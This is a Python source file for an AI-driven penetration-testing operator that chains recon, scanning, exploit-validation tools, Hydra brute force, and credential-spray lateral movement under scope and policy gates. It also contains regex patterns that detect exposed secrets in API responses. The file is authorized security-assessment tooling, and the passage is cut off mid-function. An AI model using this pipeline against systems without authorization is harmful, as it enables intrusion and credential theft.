"""AI pentest operator.

Given an authorized host/URL target, the operator runs a staged engagement —
recon → fingerprint → discovery → vulnerability scan → exploit validation —
by driving best-of-breed tools through the tool-runner sidecar, plus the
built-in web probes. When an attacker LLM is configured it writes the plan and
the executive summary and can prioritise follow-ups; offline, it follows a
sound default playbook. Each tool run becomes one Attempt (with its command +
output as steps and parsed vulnerabilities as findings).
"""
from __future__ import annotations

import ipaddress
import re
import time
from contextvars import ContextVar
from urllib.parse import urlparse

from . import access

from . import config, tools_client, untrusted
from .llm_client import ANALYTIC_TEMP, LLMClient
from .probes import all_probes
from .records import AttemptRec, StepRec

# module id -> (phase, runner tool). "web_probes" runs in-process.
MODULES = {
    "recon_naabu":         ("recon",       "naabu"),
    "recon_nmap":          ("recon",       "nmap"),
    "recon_subfinder":     ("recon",       "subfinder"),
    "recon_theharvester":  ("recon",       "theharvester"),
    "recon_dnsx":          ("recon",       "dnsx"),
    "probe_httpx":         ("fingerprint", "httpx"),
    "fingerprint_whatweb": ("fingerprint", "whatweb"),
    "waf_wafw00f":         ("fingerprint", "wafw00f"),
    "tls_tlsx":            ("fingerprint", "tlsx"),
    "discovery_ffuf":      ("discovery",   "ffuf"),
    "crawl_katana":        ("discovery",   "katana"),
    "endpoints_js":        ("discovery",   "jsendpoints"),
    "urls_gau":            ("discovery",   "gau"),
    "params_arjun":        ("discovery",   "arjun"),
    "api_scan":            ("discovery",   "__apiscan__"),
    "vuln_nuclei":         ("vuln",        "nuclei"),
    "dast_zap":            ("vuln",        "zap"),
    "tls_testssl":         ("vuln",        "testssl"),
    "cms_wpscan":          ("vuln",        "wpscan"),
    "exploits_searchsploit": ("vuln",      "searchsploit"),
    "supplychain_trivy":   ("vuln",        "trivy"),
    "sqli_sqlmap":         ("exploit",     "sqlmap"),
    "xss_dalfox":          ("exploit",     "dalfox"),
    "xss_xsstrike":        ("exploit",     "xsstrike"),
    "ssti_sstimap":        ("exploit",     "sstimap"),
    "cmdi_commix":         ("exploit",     "commix"),
    "crli_crlfuzz":        ("exploit",     "crlfuzz"),
    "secrets_gitsecrets":  ("exploit",     "gitsecrets"),
    "bruteforce_hydra":    ("exploit",     "hydra"),
    "web_probes":          ("exploit",     "__builtin__"),
}
PHASE_ORDER = ["recon", "fingerprint", "discovery", "vuln", "exploit"]

# A long engagement can outlive the authenticated session. When a re-login
# closure is supplied, re-verify the session at most this often (seconds) and
# re-authenticate if it has expired, so later-phase scans stay behind the login.
_REAUTH_INTERVAL = 180

MODULE_META = {
    "recon_nmap": ("Nmap port & service recon", "nmap"),
    "recon_naabu": ("naabu fast port discovery", "naabu"),
    "recon_subfinder": ("Subfinder subdomain enumeration", "subfinder"),
    "recon_theharvester": ("theHarvester passive OSINT (emails / subdomains)", "theHarvester"),
    "recon_dnsx": ("dnsx DNS resolution & records (A/MX/NS/TXT)", "dnsx"),
    "probe_httpx": ("httpx web probe / tech detect", "httpx"),
    "fingerprint_whatweb": ("WhatWeb fingerprinting", "whatweb"),
    "waf_wafw00f": ("WAFW00F WAF detection", "wafw00f"),
    "tls_tlsx": ("tlsx TLS fingerprint & cert hygiene", "tlsx"),
    "discovery_ffuf": ("ffuf content discovery", "ffuf"),
    "crawl_katana": ("Katana crawl / URL discovery", "katana"),
    "endpoints_js": ("JS endpoint & page discovery", "jsendpoints"),
    "urls_gau": ("gau historical URL discovery", "gau"),
    "params_arjun": ("arjun hidden-parameter discovery", "arjun"),
    "api_scan": ("OpenAPI/Swagger API surface + unauthenticated-access audit", "builtin"),
    "vuln_nuclei": ("Nuclei vulnerability scan", "nuclei"),
    "dast_zap": ("OWASP ZAP automated DAST scan", "zaproxy"),
    "tls_testssl": ("testssl.sh TLS vulnerability scan", "testssl.sh"),
    "cms_wpscan": ("wpscan WordPress scan", "wpscan"),
    "exploits_searchsploit": ("searchsploit known-exploit intel (Exploit-DB)", "searchsploit"),
    "supplychain_trivy": ("Trivy container image / repo scan — deps (SCA/CVE), IaC misconfig & secrets", "trivy"),
    "sqli_sqlmap": ("sqlmap SQLi validation", "sqlmap"),
    "xss_dalfox": ("dalfox XSS validation", "dalfox"),
    "xss_xsstrike": ("XSStrike advanced XSS (context-aware, WAF-aware)", "xsstrike"),
    "ssti_sstimap": ("SSTImap server-side template injection (Jinja2/Twig/...)", "sstimap"),
    "cmdi_commix": ("commix command-injection validation", "commix"),
    "crli_crlfuzz": ("crlfuzz CRLF injection / HTTP response splitting", "crlfuzz"),
    "secrets_gitsecrets": ("Exposed .git → secret scan", "git-dumper+trufflehog"),
    "bruteforce_hydra": ("Hydra weak/default-credential check on discovered auth services (SSH/MySQL/LDAP/RDP/FTP…)", "hydra"),
    "web_probes": ("Built-in web probes (OWASP)", "builtin"),
    "lateral_credspray": ("Credential-reuse spray (lateral movement)", "hydra"),
}


# Tools that work against a bare IP or a whole network/CIDR (host vuln scanning),
# vs. the web-path tools that need a single HTTP URL.
NETWORK_TOOLS = {"nmap", "naabu", "httpx", "nuclei"}

# Per-engagement scan profile (safe/normal/aggressive), set on a context var for
# the run's thread. None falls back to the deployment default (config.SCAN_PROFILE).
current_profile: ContextVar = ContextVar("engagement_scan_profile", default=None)

# Supply-chain artifact for this run (container image ref or git repo URL), set
# from the campaign. Trivy scans THIS, not the web target; empty → the trivy
# module is gated off (see the artifact gate in the engagement builders).
current_artifact: ContextVar = ContextVar("engagement_artifact", default="")
# Optional SECOND, low-privilege account for this run, as (cookie_header, authz).
# When set, the API scan runs authenticated authorization tests that need two
# principals: BFLA (does the low-priv account reach privileged functions?) and
# differential BOLA (can one account read another's objects?). Empty → skipped.
current_account_b: ContextVar = ContextVar("engagement_account_b", default=("", ""))

# Service/product + version banner, e.g. "Apache httpd 2.2.8", used to seed
# searchsploit from what recon/fingerprint observed.
_PRODVER = re.compile(r"([A-Za-z][A-Za-z0-9.\+\-]{1,28}?)[ /]v?(\d+\.\d+(?:\.\d+)?)")


def _service_terms(attempts) -> list[str]:
    """Collect product/version banners seen so far (nmap/naabu/httpx output and
    finding evidence) to drive searchsploit. Conservative and de-duplicated."""
    cand, seen = [], set()

    def add(s: str):
        s = re.sub(r"\s+", " ", (s or "")).strip(" .,:;—-")
        if len(s) < 3 or not re.search(r"\d", s):
            return
        key = s.lower()
        if key not in seen:
            seen.add(key)
            cand.append(s)

    for a in attempts or []:
        texts = []
        for f in (getattr(a, "findings", None) or []):
            texts.append(f.get("evidence", ""))
        for st in (getattr(a, "steps", None) or []):
            texts.extend((st.response or "").splitlines())
        for line in texts:
            m = re.search(r"open\s*[—:\-]+\s*(.+)$", line)   # nmap "80/tcp open — http Apache 2.2.8"
            if m:
                add(m.group(1))
                continue
            pm = _PRODVER.search(line)
            if pm and not line.lstrip().lower().startswith(("cve", "http/", "[", "{")):
                add(f"{pm.group(1)} {pm.group(2)}")
    return cand[:12]


def _capability_catalog(modules) -> str:
    """The toolbox the LLM may plan over: each candidate module with a one-line
    description, grouped by kill-chain phase. This is 'all our capabilities'."""
    by_phase: dict[str, list[str]] = {}
    for m in modules:
        if m not in MODULES:
            continue
        phase = MODULES[m][0]
        desc = MODULE_META.get(m, (m, MODULES[m][1]))[0]
        by_phase.setdefault(phase, []).append(f"  - {m}: {desc}")
    out = []
    for ph in PHASE_ORDER:
        rows = by_phase.get(ph)
        if rows:
            out.append(f"[{ph}]\n" + "\n".join(sorted(rows)))
    return "\n".join(out)


_CVE_DIGEST = re.compile(r"CVE-\d{4}-\d{3,7}", re.I)


def _evidence_digest(attempts, host="", lang="en", cap=9000) -> str:
    """A rich intelligence digest of what THIS run has gathered so far, so the
    planner adapts to real evidence (not just finding counts): product/versions,
    discovered endpoints, CVEs, and confirmed findings with short evidence. The
    analytical models have very large context windows, so this is kept generous.

    Leads with the structured world model (asset inventory + credentials held +
    untried credential-spray opportunities) so the planner reasons over a map,
    not only prose; the prose below still carries CVEs, endpoints and findings."""
    if not attempts:
        return "(nothing gathered yet)"
    lines = []
    try:
        from .world import WorldModel
        world = WorldModel.from_attempts(attempts, host).digest(lang)
        if world:
            lines.append(world)
    except Exception:
        pass
    terms = _service_terms(attempts)
    if terms:
        lines.append("Services/versions seen: " + ", ".join(terms[:24]))
    cves, endpoints, findings = set(), set(), []
    for a in attempts:
        for f in (getattr(a, "findings", None) or []):
            sev = f.get("severity", "info")
            title = f.get("title", "")
            ev = str(f.get("evidence", ""))[:140]
            findings.append(f"[{sev}] {title}" + (f" — {ev}" if ev else ""))
            cves.update(c.upper() for c in _CVE_DIGEST.findall(title + " " + ev))
        for st in (getattr(a, "steps", None) or []):
            resp = st.response or ""
            cves.update(c.upper() for c in _CVE_DIGEST.findall(resp))
            for u in re.findall(r"https?://[^\s'\"<>]+", resp)[:80]:
                endpoints.add(u.rstrip(".,);")[:160])
    if cves:
        lines.append("CVEs referenced: " + ", ".join(sorted(cves)[:40]))
    if endpoints:
        lines.append("Endpoints/URLs seen: " + ", ".join(sorted(endpoints)[:40]))
    if findings:
        lines.append("Confirmed/flagged so far:\n" + "\n".join(f"  - {x}" for x in findings[:50]))
    return ("\n".join(lines) or "(no notable evidence yet)")[:cap]


def _gated_run(tool, *args, **kwargs):
    """Run a tool-runner tool, unless it is out of the engagement's scope or its
    action tier exceeds the policy ceiling (core/policy.py) — then skip it and
    return a gated result, so the step is visible in the report without running."""
    from . import policy, scope
    target = args[0] if args else kwargs.get("target", "")
    sc = scope.active()
    if target and not sc.in_scope(target):
        return {"tool": tool, "available": True, "command": f"{tool} (out-of-scope)",
                "stdout": "", "findings": [], "duration_ms": 0, "gated": True,
                "observations": [f"out-of-scope: {sc.why_blocked(target) or target} — not executed"]}
    tier = policy.tool_tier(tool)
    maxt = policy.max_tier()
    if not policy.allowed(tier, maxt):
        return {"tool": tool, "available": True, "command": f"{tool} (policy-gated)",
                "stdout": "", "findings": [], "duration_ms": 0, "gated": True,
                "observations": [f"policy-gated: '{tool}' is action tier '{tier}', "
                                 f"this run's ceiling is '{maxt}' — not executed"]}
    # Apply the engagement's rate/stealth profile to every tool run.
    opts = dict(kwargs.get("options") or {})
    opts.setdefault("profile", current_profile.get() or config.SCAN_PROFILE)
    kwargs["options"] = opts
    runner = tools_client.run
    return runner(tool, *args, **kwargs)


def _tool_invocation(tool: str, url: str, host: str, attempts=None):
    """(target, options) for a tool: host-oriented tools get the bare host,
    searchsploit gets service/version terms gathered from prior attempts, and
    web-path tools get the URL."""
    if tool == "nmap":
        # Chain from naabu: scan exactly the ports recon already found open
        # (precise -sV) instead of guessing the top 200.
        dp = _discovered_ports(attempts)
        return (host, {"ports": dp}) if dp else (host, None)
    if tool in ("naabu", "tlsx"):
        return host, None
    if tool == "trivy":
        # Scans a supply-chain artifact (image ref / repo URL) from the campaign,
        # NOT the web target. Empty → the tool no-ops (and the gate drops it).
        return current_artifact.get() or "", None
    if tool == "searchsploit":
        return host, {"terms": _service_terms(attempts)}
    if tool == "hydra":
        # Brute-force the auth services actually discovered on this host.
        return host, {"ports": _discovered_ports(attempts)}
    return url, None


_PORT_OPEN = re.compile(r"(\d{1,5})/(?:tcp|udp)\s+open", re.I)


def _discovered_ports(attempts) -> list:
    """Open TCP/UDP ports seen in recon output (nmap / naabu), so a host-oriented
    exploit tool (hydra) can be pointed only at services that are actually up."""
    ports = set()
    for a in (attempts or []):
        for s in (getattr(a, "steps", None) or []):
            for m in _PORT_OPEN.finditer(s.response or ""):
                p = int(m.group(1))
                if 0 < p < 65536:
                    ports.add(p)
    return sorted(ports)


def _is_cidr(s: str) -> bool:
    """True for a multi-host network range like 10.0.0.0/24 or 2001:db8::/120."""
    try:
        return ipaddress.ip_network(s.strip(), strict=False).num_addresses > 1
    except ValueError:
        return False


def _url_and_host(endpoint: str) -> tuple[str, str]:
    e = (endpoint or "").strip()
    if "://" in e:
        return e, (urlparse(e).hostname or e)
    if _is_cidr(e):                       # IP range / CIDR → pass through to nmap/nuclei/httpx
        return e, e
    # bare host or single IP
    return "http://" + e, e.split("/")[0].split(":")[0]


def _select_for_target(chosen, host):
    """For a CIDR/range target, keep only network-capable modules (nmap/httpx/
    nuclei) so web-path tools aren't pointed at a whole subnet."""
    if not _is_cidr(host):
        return chosen
    net = [m for m in chosen if MODULES[m][1] in NETWORK_TOOLS]
    return net or [m for m in MODULES if MODULES[m][1] in NETWORK_TOOLS]


def run_engagement(endpoint, selected, allow_internal, max_steps, client: LLMClient | None = None,
                   on_attempt=None, cancelled=None, lang="en", cookies="", authz="", prior_profile="",
                   relogin=None, verify_url="", action_tier="", scan_profile="", artifact="",
                   cookies_b="", authz_b=""):
    """Dispatch: an LLM-driven closed loop when an attacker LLM is online
    (plan → choose next action from results → execute → validate → re-plan →
    summarise), else the deterministic default playbook.

    `on_attempt(a)` is called for each attempt as it is produced, so the engine
    can persist it immediately and the Live Monitor streams progress. `cancelled()`
    is polled between steps so a Stop takes effect mid-engagement. `lang` is the
    operator's UI language, so the plan/conclusions/validation/summary come back
    in Chinese or English to match the console."""
    client = client or LLMClient.attacker()
    # Per-role model routing: the mechanical, high-frequency loop calls (choosing
    # the next module, and the one-line interpretation of each tool's output) can
    # run on a separate FAST/cheap model while the deep reasoning (plan, re-plan,
    # impact, validate, summary) stays on the primary model. An unset or offline
    # fast model reuses the primary client, so behaviour is unchanged until an
    # operator configures one. These loop calls dominate serialized LLM time.
    fast = LLMClient.fast()
    if not fast.online:
        fast = client
    # Per-engagement autonomy controls (blank → deployment default). Set on this
    # run's thread so the tool gate and rate/stealth profile pick them up.
    if action_tier:
        from . import policy
        policy.current_tier.set(action_tier)
    if scan_profile:
        current_profile.set(scan_profile)
    # Supply-chain artifact (image ref / repo URL) for the trivy module; empty
    # string means "no supply-chain scan", which the artifact gate enforces.
    current_artifact.set((artifact or "").strip())
    # Publish the second (low-priv) account for the API authorization tests. Set
    # on the run's thread so _api_attempts picks it up without threading it
    # through every engagement/module signature (as tier/profile already do).
    if cookies_b or authz_b:
        current_account_b.set((tools_client.cookie_header(cookies_b), authz_b or ""))
    url, host = _url_and_host(endpoint)
    ck = tools_client.cookie_header(cookies)
    verify_url = verify_url or url
    if client.online:
        return _agentic_engagement(client, url, host, selected, allow_internal, max_steps,
                                   on_attempt, cancelled, lang, ck, authz, prior_profile,
                                   relogin, verify_url, fast=fast)
    return _playbook_engagement(client, url, host, selected, allow_internal, max_steps,
                                on_attempt, cancelled, lang, ck, authz, prior_profile,
                                relogin, verify_url)


def _emit(attempts, a, on_attempt):
    attempts.append(a)
    if on_attempt:
        try:
            on_attempt(a)
        except Exception:
            pass
    return a


def _reauth_if_expired(relogin, verify_url, cookies, authz, allow_internal, host):
    """Verify the current session; if it has expired, re-authenticate.

    Returns (cookies, authz, AttemptRec|None): the (possibly refreshed)
    credentials and a visible record when a re-login was attempted. The session
    is only replaced on a verified re-login, so a failed re-auth keeps the old
    credentials (and records the failure) rather than wiping the session."""
    from . import login
    v = login.verify_session(verify_url, cookies, authz, allow_internal)
    if v.get("ok"):
        return cookies, authz, None
    s = relogin() or {}
    newck = tools_client.cookie_header(s.get("cookies") or "")
    newaz = s.get("authz") or ""
    if s.get("ok") and (newck or newaz):
        rec = AttemptRec("auth-reauth", f"Re-authenticate expired session for {host}",
                         [StepRec("login", "session expired mid-engagement",
                                  s.get("diag", ""), "auto re-login")], True, 1.0, phase="plan")
        return (newck or cookies), (newaz or authz), rec
    rec = AttemptRec("auth-reauth", f"Session expired for {host} — re-login failed",
                     [StepRec("login", "session expired mid-engagement",
                              s.get("diag", "") or v.get("diag", ""), "auto re-login")],
                     False, 0.0, phase="plan")
    return cookies, authz, rec


def _playbook_engagement(client, url, host, selected, allow_internal, max_steps,
                         on_attempt=None, cancelled=None, lang="en", cookies="", authz="",
                         prior_profile="", relogin=None, verify_url=""):
    attempts: list[AttemptRec] = []
    # Keep the authenticated session fresh across a long run (see _REAUTH_INTERVAL).
    _last_auth = [time.time()]
    def _refresh():
        nonlocal cookies, authz
        if not relogin or time.time() - _last_auth[0] < _REAUTH_INTERVAL:
            return
        _last_auth[0] = time.time()
        cookies, authz, rec = _reauth_if_expired(relogin, verify_url, cookies, authz,
                                                 allow_internal, host)
        if rec is not None:
            _emit(attempts, rec, on_attempt)

    # ---- AI plan (or deterministic note) ----
    chosen = [m for m in MODULES if m in selected] or list(MODULES)
    chosen = _artifact_gate(_select_for_target(chosen, host))
    plan_txt = _plan(client, url, host, chosen, lang, prior_profile)
    _emit(attempts, AttemptRec("engagement-plan", f"Plan an authorized assessment of {host}",
                               [StepRec("plan", f"target={url}  scope-host={host}", plan_txt,
                                        "AI operator plan" if client.online else "default playbook")],
                               False, 0.0, phase="plan"), on_attempt)

    # ---- ordered tool runs ----
    ordered = sorted(chosen, key=lambda m: PHASE_ORDER.index(MODULES[m][0]))
    budget = max_steps
    for mod in ordered:
        if budget <= 0 or (cancelled and cancelled()):
            break
        _refresh()
        phase, tool = MODULES[mod]
        budget -= 1
        if tool == "__builtin__":
            for a in _web_probe_attempts(url, lang, cookies, authz, allow_internal):
                _emit(attempts, a, on_attempt)
            continue
        if tool == "__apiscan__":
            for a in _api_attempts(url, lang, cookies, authz, allow_internal):
                _emit(attempts, a, on_attempt)
            continue
        tgt, opts = _tool_invocation(tool, url, host, attempts)
        res = _gated_run(tool, tgt, options=opts, allow_internal=allow_internal,
                               cookies=cookies, auth_header=authz)
        _emit(attempts, _attempt_from_tool(mod, phase, res, lang), on_attempt)
        if tool == "jsendpoints":   # scan the discovered backend surface
            for sa in _scan_discovered(res, allow_internal, lang, cookies, authz):
                _emit(attempts, sa, on_attempt)

    # ---- post-exploitation: refire confirmed vectors for impact + chaining ----
    for a in _postexploit_harvest(url, attempts, allow_internal, lang):
        _emit(attempts, a, on_attempt)

    # ---- lateral movement: spray harvested credentials across discovered services ----
    for a in _credential_propagation(host, attempts, allow_internal, lang):
        _emit(attempts, a, on_attempt)

    # ---- auto-verify EVERY discovered vuln (not just PHP) ----
    for a in _exploit_verification(url, attempts, lang, cookies, authz, allow_internal):
        _emit(attempts, a, on_attempt)

    # ---- post-exploitation impact assessment (read-only, online only) ----
    imp = _impact(client, host, attempts, lang)
    if imp:
        _emit(attempts, AttemptRec("post-exploitation", f"Assess realised impact for {host}",
                                   [StepRec("report", "post-exploitation impact assessment", imp,
                                            "AI operator impact")], False, 0.0, phase="postexploit"), on_attempt)

    # ---- AI executive summary ----
    summary = _summary(client, host, attempts, lang, impact=imp)
    _emit(attempts, AttemptRec("engagement-summary", f"Summarise findings for {host}",
                               [StepRec("report", "executive summary", summary,
                                        "AI operator summary" if client.online else "auto summary")],
                               False, 0.0, phase="report"), on_attempt)
    return attempts


def _attempt_from_tool(mod, phase, res, lang="en") -> AttemptRec:
    name, _ = MODULE_META.get(mod, (mod, mod))
    zh = lang == "zh"
    if not res.get("available", True):
        err = str(res.get("error", "") or "")
        # Distinguish a genuine missing tool from a runner transport/5xx error —
        # the latter is NOT "not installed" and was previously mislabelled as such.
        runner_err = ("runner" in err.lower()) or ("unreachable" in err.lower())
        if runner_err:
            tag = "[工具运行器错误] " if zh else "[tool-runner error] "
            rat = ("工具运行器返回错误（非工具缺失）。" if zh else "Tool-runner returned an error (not a missing tool).")
        else:
            tag = "[工具运行器未安装此工具] " if zh else "[tool not installed in tool-runner] "
            rat = ("该工具在工具运行器中不可用。" if zh else "Tool unavailable.")
        return AttemptRec(name, f"Run {mod}",
                          [StepRec("tool", res.get("command", mod), tag + err,
                                   f"{phase}: {name}")],
                          False, 0.0, rationale=rat, phase=phase, errored=runner_err)
    if res.get("gated"):
        # Withheld by the policy ceiling — visible, but NOT a clean "no findings"
        # result (the capability simply never ran).
        rat = ("策略限制：该动作的风险层级超过本次运行上限，未执行（非漏洞缺失，不能视为无问题）。" if zh
               else "policy-gated: this action's risk tier exceeds the run ceiling — not executed "
                    "(absence of a finding here is NOT a clean result).")
        return AttemptRec(name, f"Run {mod}",
                          [StepRec("tool", res.get("command", mod), rat, f"{phase}: {name}")],
                          False, 0.0, rationale=rat, phase=phase)
    findings = res.get("findings", []) or []
    obs = res.get("observations", []) or []
    out = (res.get("stdout", "") or "")
    # A tool that came back with NO return code but an error set did not complete
    # (timeout / spawn failure) — that is OUR tool failing, not a clean scan. A
    # gated (policy/scope) skip is intentional, not an error. Mark a real failure
    # so it can never be shown or summarised as "no problem".
    tool_failed = (res.get("returncode") is None and bool(res.get("error"))
                   and not res.get("gated"))
    body = out
    if obs:
        body = "OBSERVATIONS:\n" + "\n".join(obs[:40]) + ("\n\n---\n" + out if out else "")
    if res.get("error"):
        body += f"\n[error] {res['error']}"
    success = bool(findings)
    evidence = findings[0].get("evidence", "") if findings else ""
    if tool_failed:
        err = str(res.get("error", "") or "")
        rationale = (f"{name}：工具执行未完成（{err}）——本项检测未完成，结论不可信，不能视为无问题。" if zh
                     else f"{name}: tool run did not complete ({err}) — this check is INCOMPLETE and is "
                          "NOT a clean result.")
    elif zh:
        rationale = (f"{name}：发现 {len(findings)} 项问题。" if findings
                     else f"{name}：未发现问题；{len(obs)} 条观测。")
    else:
        rationale = (f"{len(findings)} finding(s) from {name}." if findings
                     else f"No findings from {name}; {len(obs)} observation(s).")
    return AttemptRec(name, f"Run {mod}",
                      [StepRec("tool", res.get("command", mod), body[:6000],
                               f"{phase}: {name}", res.get("duration_ms", 0))],
                      success, 1.0 if success else 0.0, evidence, rationale,
                      findings=findings, phase=phase, errored=tool_failed)


_API_SPEC_PATHS = ["/openapi.json", "/swagger.json", "/v3/api-docs", "/v2/api-docs",
                   "/api-docs", "/swagger/v1/swagger.json", "/v2/swagger.json",
                   "/api/openapi.json", "/api/swagger.json", "/openapi.yaml"]


def _api_operations(spec: dict) -> list:
    """(method, path, secured) per operation. An operation requires auth when it
    has a non-empty op-level `security`, or (absent that) a non-empty global
    `security`. An explicit `security: []` marks the operation public."""
    global_sec = bool(spec.get("security"))
    ops = []
    for path, item in (spec.get("paths") or {}).items():
        if not isinstance(item, dict):
            continue
        for method, op in item.items():
            if method.lower() not in ("get", "post", "put", "patch", "delete", "head", "options"):
                continue
            op = op if isinstance(op, dict) else {}
            sec = op.get("security")
            secured = bool(sec) if sec is not None else global_sec
            ops.append((method.upper(), path, secured))
    return ops


def _api_concrete_path(path: str):
    """Fill path params with a benign '1'; None if odd templating remains."""
    concrete = re.sub(r"\{[^{}/]+\}", "1", path or "")
    if "{" in concrete or "}" in concrete or not concrete.startswith("/"):
        return None
    return concrete


def _api_attempts(url, lang="en", cookies="", authz="", allow_internal=False,
                  cookies_b="", authz_b="") -> list[AttemptRec]:
    """API pentest: discover an OpenAPI/Swagger spec, enumerate the operation
    surface into the record, and check whether endpoints the spec marks as
    requiring auth are reachable WITHOUT credentials (OWASP API2/API5 broken
    authentication). Benign: GET only, path params filled with '1', capped."""
    import json  # noqa: F401  (spec is parsed via httpx .json())
    from . import policy
    if not policy.allowed("active", policy.max_tier()):
        return []
    base = url.rstrip("/")
    ahdrs = {"User-Agent": "Dagger-AI/operator"}
    if cookies:
        ahdrs["Cookie"] = cookies
    if authz:
        ahdrs["Authorization"] = authz
    try:
        authed = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT,
                               follow_redirects=True, headers=ahdrs)
    except Exception:
        return []
    spec, spec_url = None, ""
    for p in _API_SPEC_PATHS:
        try:
            r = authed.get(base + p)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        try:
            d = r.json()
        except Exception:
            continue
        if isinstance(d, dict) and (d.get("openapi") or d.get("swagger") or d.get("paths")):
            spec, spec_url = d, base + p
            break
    if not spec:
        return []
    ops = _api_operations(spec)
    ver = spec.get("openapi") or spec.get("swagger") or "?"
    out = [AttemptRec("api-surface", f"Enumerate the API surface of {base}",
                      [StepRec("request", f"GET {spec_url}",
                               "\n".join(f"{m} {p}" + (" [auth]" if s else "") for m, p, s in ops[:60]),
                               f"OpenAPI {ver} · {len(ops)} operations")],
                      False, 0.0, evidence=f"{len(ops)} operations discovered at {spec_url}",
                      phase="discovery")]
    # Unauthenticated-access audit: a spec-protected GET that answers with no
    # credentials means the server does not enforce its declared auth.
    try:
        anon = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT,
                             follow_redirects=True, headers={"User-Agent": "Dagger-AI/operator"})
    except Exception:
        return out
    checked = 0
    for method, path, secured in ops:
        if checked >= 25:
            break
        if method != "GET" or not secured:
            continue
        concrete = _api_concrete_path(path)
        if concrete is None:
            continue
        checked += 1
        try:
            r = anon.get(base + concrete)
        except Exception:
            continue
        if r.status_code in (200, 201):
            ev = f"GET {concrete} → HTTP {r.status_code} without authentication"
            out.append(AttemptRec(
                "api-broken-auth", "Reach a spec-protected API endpoint unauthenticated",
                [StepRec("request", f"GET {base + concrete}  (no credentials)", (r.text or "")[:400],
                         "the OpenAPI spec marks this operation as requiring auth")],
                True, 0.9, evidence=ev,
                findings=[{"title": "API broken authentication / access control",
                           "severity": "high", "owasp": "A01", "mitre": "T1190", "evidence": ev,
                           "description": "An operation the OpenAPI spec marks as requiring authentication "
                                          "returned success to an unauthenticated request — the server does "
                                          "not enforce the declared auth (OWASP API2:2023 / API5:2023).",
                           "remediation": "Enforce authentication and object/function-level authorization "
                                          "server-side on every non-public operation; never rely on the "
                                          "client or on a spec security scheme honoured only in docs."}],
                phase="exploit"))
    out += _api_data_exposure(base, authed, ops)
    # Authenticated authorization tests. With a second (low-priv) account we can
    # CONFIRM cross-account access (differential BOLA) and privileged-function
    # reach (BFLA); without one, fall back to the weaker single-account BOLA
    # proxy. The second account comes from the run's context (see run_engagement).
    cb, ab = current_account_b.get()
    if cookies_b:
        cb = cb or cookies_b
    if authz_b:
        ab = ab or authz_b
    authed_b = None
    if cb or ab:
        bhdrs = {"User-Agent": "Dagger-AI/operator"}
        if cb:
            bhdrs["Cookie"] = cb
        if ab:
            bhdrs["Authorization"] = ab
        try:
            authed_b = access.client(url, allow_internal, timeout=config.REQUEST_TIMEOUT,
                                     follow_redirects=True, headers=bhdrs)
        except Exception:
            authed_b = None
    if authed_b is not None:
        out += _api_bola_diff(base, authed, authed_b, ops)
        out += _api_bfla(base, authed_b, ops)
    else:
        out += _api_bola(base, authed, ops)
    return out


_API_ID_PARAM = re.compile(r"(?i)id$")
# Sensitive content in an API response (excessive data exposure, OWASP API3).
_API_SECRET_FIELD = re.compile(
    r'"(?:password|passwd|secret|api[_-]?key|apikey|access[_-]?token|refresh[_-]?token'
    r'|secret[_-]?access[_-]?key|private[_-]?key|client[_-]?secret|authorization|ssn'
    r'|credit[_-]?card|card[_-]?number)"'
    r'\s*:\s*"?[^",\s}\]][^",}\]]*', re.I)
_API_EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.[\w.-]+")
_API_PAN = re.compile(r"\b(?:\d[ -]?){13,16}\b")


def _api_data_exposure(base, authed, ops) -> list[AttemptRec]:
    """Excessive data exposure audit (OWASP API3): read GET endpoints with the
    authenticated session and flag a response that leaks credentials/secrets,
    card/PAN-like numbers, or bulk PII. Benign (GET reads only), bounded."""
    out: list[AttemptRec] = []
    checked, seen_paths = 0, set()
    for method, path, _secured in ops:
        if checked >= 10:
            break
        if method != "GET":
            continue
        concrete = _api_concrete_path(path)
        if concrete is None or concrete in seen_paths:
            continue
        seen_paths.add(concrete)
        checked += 1
        try:
            r = authed.get(base + concrete)
        except Exception:
            continue
        if r.status_code not in (200, 201):
            continue
        body = (r.text or "")[:6000]
        hits = []
        m = _API_SECRET_FIELD.search(body)
        if m:
            hits.append("credential/secret field (" + m.group(0)[:48] + "…)")
        if _API_PAN.search(body):
            hits.append("card/PAN-like number")
        emails = set(_API_EMAIL.findall(body))
        if len(emails) >= 10:
            hits.append(f"{len(emails)} email addresses (bulk PII)")
        if not hits:
            continue
        severe = any(k in h for h in hits for k in ("credential", "secret", "card"))
        ev = f"GET {concrete} response exposes: " + "; ".join(hits)
        out.append(AttemptRec(
            "api-data-exposure", "Inspect an API response for excessive/sensitive data",
            [StepRec("request", f"GET {base + concrete}", body[:400], "authenticated response inspection")],
            True, 0.7, evidence=ev,
            findings=[{"title": "API excessive data exposure", "severity": "high" if severe else "medium",
                       "owasp": "A01", "mitre": "T1213", "evidence": ev,
                       "description": "An API response returned sensitive data (credentials/secrets, card/PAN-"
                                      "like numbers, or bulk PII) to the caller — excessive data exposure "
                                      "(OWASP API3:2023). The server should return only the fields the caller needs.",
                       "remediation": "Return the minimum fields required; never include secrets/credentials or "
                                      "other users' PII in a response; filter server-side, not in the client."}],
            phase="exploit"))
    return out


def _api_bola(base, authed, ops) -> list[AttemptRec]:
    """BOLA / IDOR audit (OWASP API1): on a protected endpoint that takes a
    single object id in the path, enumerate a few ids with the SAME authenticated
    session. If distinct objects come back, object-level authorization is likely
    not enforced. Reported as a medium 'potential' finding (single-account proxy;
    confirm the objects belong to different owners). Benign: GET reads only."""
    out: list[AttemptRec] = []
    checked = 0
    for method, path, secured in ops:
        if checked >= 10:
            break
        if method != "GET" or not secured:
            continue
        params = re.findall(r"\{([^{}/]+)\}", path)
        if len(params) != 1 or not _API_ID_PARAM.search(params[0]):
            continue
        checked += 1
        seen = {}
        for oid in ("1", "2", "3", "99999"):
            cpath = path.replace("{" + params[0] + "}", oid)
            if "{" in cpath:
                continue
            try:
                r = authed.get(base + cpath)
            except Exception:
                continue
            if r.status_code == 200:
                body = (r.text or "")[:400]
                seen[oid] = (len(body), body[:120])
        if len(seen) >= 2 and len({fp for fp in seen.values()}) >= 2:
            ids = ",".join(seen)
            ev = f"GET {path} returned distinct objects for ids {{{ids}}} with one authenticated session"
            out.append(AttemptRec(
                "api-bola", "Read multiple objects by enumerating an id on a protected endpoint",
                [StepRec("request", f"GET {base + path} with id in {{{ids}}}",
                         "distinct HTTP 200 objects per id", "authenticated single-account id enumeration")],
                True, 0.6, evidence=ev,
